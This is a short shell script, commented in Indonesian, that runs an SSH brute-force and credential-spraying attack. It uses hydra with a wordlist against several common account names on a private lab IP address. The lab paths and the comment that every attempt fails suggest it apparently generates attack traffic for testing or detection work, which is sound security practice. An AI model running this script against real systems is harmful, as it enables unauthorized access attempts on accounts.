#!/bin/sh
# Brute force SSH berupa credential spraying ke beberapa akun. Tiap kombinasi gagal,
# dan karena server membatasi percobaan per koneksi, tiap akun membuka banyak koneksi.
T=172.30.0.10
echo "brute force mulai $(date +%T)"
for u in labuser admin root test oracle postgres; do
  hydra -l "$u" -P /lab/wordlist.txt -t 16 -W 1 -f "ssh://$T" 2>/dev/null || true
done
echo "brute force selesai $(date +%T)"
